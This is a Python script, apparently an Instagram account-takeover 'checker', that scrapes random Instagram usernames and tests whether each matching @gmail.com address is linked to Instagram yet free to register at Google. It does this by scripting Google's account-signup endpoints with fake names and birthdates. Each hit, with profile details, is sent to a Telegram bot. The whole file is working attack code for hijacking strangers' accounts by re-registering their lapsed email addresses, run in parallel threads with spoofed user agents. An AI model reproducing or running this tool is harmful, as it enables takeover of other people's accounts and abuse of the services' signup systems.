import requests,random
import os
from requests.adapters import HTTPAdapter
from requests.sessions import Session
from user_agent import generate_user_agent as ua
from faker import Faker
from rich import print as p
from threading import Thread
import json
import string
GN,BN,GE,BE=0,0,0,0
Fk=Faker()
se=Session()
R1='\033[1;31m'
G1='\033[1;32m'
Y1='\033[1;33m'
B1='\033[1;34m'
P1='\033[1;35m'
C1='\033[1;36m'
W1='\033[1;39m'
ID=input(f'{W1}[{C1}+{W1}]{Y1}Enter Your Id:{R1}')
Token=input(f'{W1}[{C1}+{W1}]{Y1}Enter Your Token:{R1}')
os.system('clear')
def Info(user):
	se.mount('https://', HTTPAdapter())
	headers = {
	'User-Agent': str(ua()),
	}
	
	response = se.get(url =f'https://www.instagram.com/{user}', headers=headers).text
	try:
		name=response.split('"meta":{"title":"')[1].split(' (')[0]
		name = bytes(name, "utf-8").decode("unicode_escape")
		userid=response.split('"user_id":"')[1].split('",')[0]
		#user=response.split('"username":"')[1].split('"')[0]
		fol=response.split('property="og:description" content="')[1].split('Followers')[0]
		follow=response.split('Followers,')[1].split('Following')[0]
		post=response.split('Following,')[1].split('Posts')[0]
		Id=int(userid)
		if 1 < Id <= 1278889:
			date = 2010
		elif 1279000 <= Id <= 17750000:
			date = 2011
		elif 17750001 <= Id <= 279760000:
			date = 2012
		elif 279760001 <= Id <= 900990000:
			date = 2013
		elif 900990001 <= Id <= 1629010000:			date = 2014
		elif 1629010001 <= Id <= 2369359761:
			date = 2015
		elif 2369359762 <= Id <= 4239516754:
			date = 2016
		elif 4239516755 <= Id <= 6345108209:
			date = 2017
		elif 6345108210 <= Id <= 10016232395:
			date = 2018
		elif 10016232396 <= Id <= 27238602159:	
			date = 2019
		elif 27238602160 <= Id <= 43464475395:
			date = 2020
		elif 43464475396 <= Id <= 50289297647:
			date = 2021
		elif 50289297648 <= Id <= 57464707082:
			date = 2022
		elif 57464707083 <= Id <= 63313426938:
			date = 2023
		else:
			date = '2024 - 2025'
	except:
		name=None
		userid=None
		follow=None
		fol=None
		post=None
		date=None
	info=f'''
	⌁⌁⌁⌁⌁⌁⌁⌁⌁⌁⌁⌁⌁⌁⌁⌁⌁⌁⌁⌁⌁⌁⌁⌁⌁⌁⌁
	name⌁︙{name} ↫
	email⌁︙{user}@gmail.com ↫
	username⌁︙{user} ↫
	id⌁︙{userid} ↫
	following⌁︙{follow} ↫
	followers⌁︙{fol} ↫
	post⌁︙{post} ↫
	date⌁︙{date} ↫
	link ⌁︙https://www.instagram.com/{user}
	⌁⌁⌁⌁⌁⌁⌁⌁⌁⌁⌁⌁⌁⌁⌁⌁⌁⌁⌁⌁⌁⌁⌁⌁⌁⌁⌁
	By:@GN_R7 & Ch:@GN_RQ
	'''
	requests.post(f'''https://api.telegram.org/bot{Token}/sendMessage?chat_id={ID}&text={info} ''')
def gmail(username):
	global GN,BN,GE,BE
	name=str(Fk.name())
	year=str(random.randrange(1980,2010))
	month=str(random.randrange(1,12))
	day=str(random.randrange(1,28))
	headers = {
	    'authority': 'accounts.google.com',
	    'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
	    'accept-language': 'ar-EG,ar;q=0.9,en-US;q=0.8,en;q=0.7',
	    'user-agent': str(ua()),
	    'x-chrome-connected': 'source=Chrome,eligible_for_consistency=true',
	    'x-client-data': 'CMbxygE=',
	}
	params = {
	    'biz': 'false',
	    'continue': 'http://support.google.com/mail/answer/56256?hl=ar',
	    'ec': 'GAlAdQ',
	    'flowEntry': 'SignUp',
	    'flowName': 'GlifWebSignIn',
	    'hl': 'ar',
	    'authuser': '0',
	}
	
	res = se.get('https://accounts.google.com/lifecycle/flows/signup', params=params,headers=headers)
	
	TL=res.url.split('TL=')[1].split()[0]
	at=res.text.split('"SNlM0e":"')[1].split('"')[0].replace(':','%3A')
	xr=res.text.split('"Qzxixc":"')[1].split('"')[0]
	
	headers = {
	    'authority': 'accounts.google.com',
	    'accept': '*/*',
	    'accept-language': 'ar-EG,ar;q=0.9,en-US;q=0.8,en;q=0.7',
	    'content-type': 'application/x-www-form-urlencoded;charset=UTF-8',
	    'user-agent': str(ua()),
	    'x-chrome-connected': 'source=Chrome,eligible_for_consistency=true',
	    'x-client-data': 'CMbxygE=',
	    'x-goog-ext-278367001-jspb': '["GlifWebSignIn"]',
	    'x-goog-ext-391502476-jspb': f'["{xr}"]',
	    'x-same-domain': '1',
	}
	
	params = {
	    'rpcids': 'E815hb',
	    'source-path': '/lifecycle/steps/signup/name',
	    'f.sid': '8878106518468624430',
	    'bl': 'boq_identity-account-creation-evolution-ui_20250319.07_p0',
	    'hl': 'ar',
	    'TL': TL,
	    '_reqid': '129653',
	    'rt': 'c',
	}
	
	data = f'f.req=%5B%5B%5B%22E815hb%22%2C%22%5B%5C%22{name}%D8%AC%D9%86%D8%B1%D8%A7%D9%84%5C%22%2C%5C%22%5C%22%2Cnull%2Cnull%2Cnull%2C%5B%5D%2Cnull%2C1%5D%22%2Cnull%2C%22generic%22%5D%5D%5D&at={at}&'
	
	rex = se.post(
	    'https://accounts.google.com/lifecycle/_/AccountLifecyclePlatformSignupUi/data/batchexecute',
	    params=params,
	    headers=headers,
	    data=data,
	)
	
	
	
	headers = {
	    'authority': 'accounts.google.com',
	    'accept': '*/*',
	    'accept-language': 'ar-EG,ar;q=0.9,en-US;q=0.8,en;q=0.7',
	    'content-type': 'application/x-www-form-urlencoded;charset=UTF-8',
	    'user-agent': str(ua()),
	    'x-chrome-connected': 'source=Chrome,eligible_for_consistency=true',
	    'x-client-data': 'CMbxygE=',
	    'x-goog-ext-278367001-jspb': '["GlifWebSignIn"]',
	    'x-goog-ext-391502476-jspb': f'["{xr}"]',
	    'x-same-domain': '1',
	}
	
	params = {
	    'rpcids': 'eOY7Bb',
	    'source-path': '/lifecycle/steps/signup/birthdaygender',
	    'f.sid': '8878106518468624430',
	    'bl': 'boq_identity-account-creation-evolution-ui_20250319.07_p0',
	    'hl': 'ar',
	    'TL': TL,
	    '_reqid': '429653',
	    'rt': 'c',
	}
	data = f'f.req=%5B%5B%5B%22eOY7Bb%22%2C%22%5B%5B{year}%2C{month}%2C{day}%5D%2C1%2Cnull%2Cnull%2Cnull%2C%5C%22%3Ce7dqt-8CAAYS9oQNMvaNI-E0kDL2R8b0ADQBEArZ1Ii0ewZerS_7PBbUbK96k4d-7EUxCP2CNXM6XGobK0PC7E4HshzM1i7q2FVJ94jazQAAAwedAAAAKqcBB7EATTRIdjiLSgfcYKbEmqvAUgvTdx47_HplH3SQ0tr7csO3cf_aXFTEVFv9kA1RjEYYe9qfVreYjX4nVaFxRkvoFij3x6CiWd_z9-QD6m1bVgaqUu8nJlmtfsAihcv-HolbkeE8dfLkxoQtSyA_uhBUsZFX6A56Ul-A2T4c__nyopEGMXYZbvo2yorCm1rfQhJqwnHJCLT5xAACQg0fFT_yvhQj_3WSPfDc7QANHJgxzcH6kdHY0n-U_U1gbi0eJ0B0hrq_BTWwcPrGQAhBIgJBkMsXgu3eo3Mdx0zXF_0rNfkpF_8HSycSWLNTR38PS__rB1LvS5P2YRtCRavP9byAZ-CN_roEhEc9Qx3OI_VWdUlCASoMYp3lX1TapTw-KcHNA481z5tGLY__Z5CdTUyHtqeEJcOI1pU0axO0q2ATMZXO0P9YdP9NlO5Qhdubh90ZaT1O3zmDPoGiHYZ8ol0qRsxKwDwsqh8OpxaIShfjura9MnJj0Rn3ZcW2Pbvmg2vjpGobqe7X5hwrjytE5WsYtZgoUSQFUgIgqCdKs70n_mDvItjF2fEGu0g9q7a6ozXJR2-ZTUxpbMIktze_ttp_rICWGXBo1N3VIz0fgRHKEfd1E--QQ4MV9n6Fl_EkhphO5fUJFGYitCK1OEBjZL3sG6TxUxwLzq5bZwT0_x3_w2iZZFWad4oaI9UiIgHs09PSj7O0oV1IZcaL2MxPlrSP4_oXpgb8WS_TeovMGaYNtERgJEkjywqOIQU86X-O5rySXn3_ZyFBBaBDRhhWtJ93_4TIUe7Xb6zrNOpH9lhFWPV8j9sD_f_78HwE1MMCVPZ4_Yb-YxPODcvpAyl7_LgxY0IbIuqntFiGdLH277Hgj2LdEf-GwSNXDONR8bgD_f8Hd2ynPWu6aiiXGqDAF6zqUSk_8gGYcPaVKvj-xR-Ay8eBeZg32brhuFiDbDbd-7aWuJ_qvP9F5CvIPbaMh1IMUuCq18Ek7zjxh4nRLs8oN_Bf4biSl5_-9A9svKzrS_BMqfC2GYmBkWyCaf50TJ8ImgAFdA3xSerzi5UTahcK6F3B7E2wuH8sUi-yEDi_VHX9zAatz8A8WFSuK_D1Fp6kHEMOXtDjI4iDZHIn-ytQGNeoJoKhTfoPlQ4vhDtzH1BP3RuqzuHyGxCvbwvclsl4rV4gEqcR7hxuzt6WRmn6KGP4UXncpZKi0SliLpPCQMLLtdUvZqUhaN9FYMkdp2AkVJC4qhmbYsQYQBGAzklyvjUCh4DoQs9mhl9HlSMjcpCV-OJkCKMcButOvDrD0nQuANzusT419Ox1oVgEsUMdErZfywBm7YDqGth1T97anpiAeFG_QeDabJzidbHSD6WRgqwFs4dJ9mv7M5HPg2xX5j10244kIbc5UQgL68TVClLj83QNdpSZZMu5kNREbjOs3NELDv4f2wVzI5cFQyld0PkGfsI4CgobzFXgkqcyKbvmi4TkmCH6jkzJK8bx986hQGjVdX31Gg9bexhNXD2wlohQQfQUwpxIKu2TLFT_TZyPMGAIlFw89NHAH-NXSa1oXuOY_zgH7T2ESNQ4P3DjkUGPOBxl6AyqEh2DkKbwvOhRP3Yo7ceAVMpwxKYjwmaHD6OmZhnNF603lgvuKPfjdIwgYL66EnYel7S5tY3MOHlTFeM29gMzh8nC86bTKZwxRf2KlT5b-8mGAbrEcggQXdZp7PBi5M5xw9KxboB_Jf_mpgoRBl-_tgsWiQil4VVWICp-QVB94lLM1UWwGBR34kb5IbDDbl7LE-9s1qGcNVGL6q6YLRiJjL1M-roVJSn-JZQEuzoG7pBceotln2l87YTtN2jTB0w_xBtzH_O8H18cwF0QMNWwO_F-AsM21hmKPNCFoctsTWdmiPR4D2py1MjaNZoQe499SxOUGsFyiUI-ij2B2HNB_5LWUUxA4i9M9hQXE2bN8jqYc-AWq9hauHIXfkin5JpUoEPuLa4xyL2dwUZYK1xrg8gWOGhW0o9dLvWewAhM12XFUyXVHvIjUdJgqX26T3wmIJW6AiEAhvWHyuhoDQQuUG30mJeeG4YLm2_LORmSa6QGmmPjXAkFt-mMcvVAep3AjteJTozNvKAXIp5kd35fyJtLgkMRP-J1IqhyneiuajBTvldAXxBZsh5SzmMamwzjnrOzZ-yD94odwwiBduS16F2yiz3N5-pOqklt3AiRTD13-CRniPl6MASfSujoX3XADBAJujd6eURxhbx-ef_RhxdbpucwtDc2tmaL9LFjHh-RUDROvHOS1dKKCH31TtrnwjOjYG-shDoYsF0zRl7cUVzMNdVOxQ_jB7ttmFeEWX2mgkDJ6M78DdwcyRvtYH2tb8uNOXXa5WQwvgmk7L7-Aa1Zn10%5C%22%2C%5Bnull%2Cnull%2C%5C%22http%3A%2F%2Fsupport.google.com%2Fmail%2Fanswer%2F56256%3Fhl%3Dar%5C%22%2Cnull%2Cnull%2Cnull%2C%5B%5C%22GAlAdQ%5C%22%5D%5D%5D%22%2Cnull%2C%22generic%22%5D%5D%5D&at={at}&'
	
	response = se.post(
	    'https://accounts.google.com/lifecycle/_/AccountLifecyclePlatformSignupUi/data/batchexecute',
	    params=params,
	    headers=headers,
	    data=data,
	)
	
	headers = {
	    'authority': 'accounts.google.com',
	    'accept': '*/*',
	    'accept-language': 'ar-EG,ar;q=0.9,en-US;q=0.8,en;q=0.7',
	    'content-type': 'application/x-www-form-urlencoded;charset=UTF-8',
	    'user-agent': str(ua()),
	    'x-chrome-connected': 'source=Chrome,eligible_for_consistency=true',
	    'x-client-data': 'CMbxygE=',
	    'x-goog-ext-278367001-jspb': '["GlifWebSignIn"]',
	    'x-goog-ext-391502476-jspb': f'["{xr}"]',
	    'x-same-domain': '1',
	}
	
	params = {
	    'rpcids': 'NHJMOd',
	    'source-path': '/lifecycle/steps/signup/username',
	    'f.sid': '8878106518468624430',
	    'bl': 'boq_identity-account-creation-evolution-ui_20250319.07_p0',
	    'hl': 'ar',
	    'TL': TL,
	    '_reqid': '1029653',
	    'rt': 'c',
	}
		
	data = f'f.req=%5B%5B%5B%22NHJMOd%22%2C%22%5B%5C%22{username}%5C%22%2C1%2C0%2Cnull%2C%5Bnull%2Cnull%2Cnull%2Cnull%2C0%2C196219%5D%2C0%2C40%5D%22%2Cnull%2C%22generic%22%5D%5D%5D&at={at}&'
	
	reg = se.post(
	    'https://accounts.google.com/lifecycle/_/AccountLifecyclePlatformSignupUi/data/batchexecute',
	    params=params,
	    headers=headers,
	    data=data,
	).text
	if 'password' in reg:
		Info(username)
		GE+=1
		os.system('clear')
		p(f'[green bold]God IN[yellow bold]:[green bold]{GN} [red bold]Bad EM[yellow bold]:[red bold]{BE} [green bold]God EM[yellow bold]:[green bold]{GE} [red bold]Bad IN[yellow bold]:[red bold]{BN}')
	else:
		BE+=1
		os.system('clear')
		p(f'[green bold]God IN[yellow bold]:[green bold]{GN} [red bold]Bad EM[yellow bold]:[red bold]{BE} [green bold]God EM[yellow bold]:[green bold]{GE} [red bold]Bad IN[yellow bold]:[red bold]{BN}')
def insta(username):
	global GN,BN,GE,BE
	crf = requests.post('https://www.instagram.com/api/v1/web/accounts/check_email/',
		).cookies.get_dict()['csrftoken']
	he = {
		    'user-agent': str(ua()),
		    'x-csrftoken': crf,
		    'x-ig-app-id': '936619743392459',
		}
	data = {
		    'email': username+'@gmail.com',
		}
	res = requests.post('https://www.instagram.com/api/v1/web/accounts/check_email/',headers=he,
		data=data,
		).text
	if "email_is_taken" in res:
		GN+=1
		gmail(username)
		os.system('clear')
		p(f'[green bold]God IN[yellow bold]:[green bold]{GN} [red bold]Bad EM[yellow bold]:[red bold]{BE} [green bold]God EM[yellow bold]:[green bold]{GE} [red bold]Bad IN[yellow bold]:[red bold]{BN}')
	else:
		BN+=1
		os.system('clear')
		p(f'[green bold]God IN[yellow bold]:[green bold]{GN} [red bold]Bad EM[yellow bold]:[red bold]{BE} [green bold]God EM[yellow bold]:[green bold]{GE} [red bold]Bad IN[yellow bold]:[red bold]{BN}')
def Get_Users():
	while True:
		data = {
				'lsd': ''.join(random.choices(string.ascii_letters + string.digits, k=32)),
				'variables': json.dumps({
	            'id': int(random.randrange(1629010000, 2500000000)),
	            'render_surface': 'PROFILE'
	            }),
	            'doc_id': '25618261841150840'
	        }
		headers = {'X-FB-LSD': data['lsd']}
		try:
			response = requests.post('https://www.instagram.com/api/graphql', headers=headers, data=data)
			user = response.json().get('data', {}).get('user', {})
			username = user.get('username')
			if '_' not in username:
				if len(username) >=6:
					insta(username)
				else:
					pass
			else:
				pass
		except:
			Get_Users()
for i in range(10):
	Thread(target=Get_Users).start()
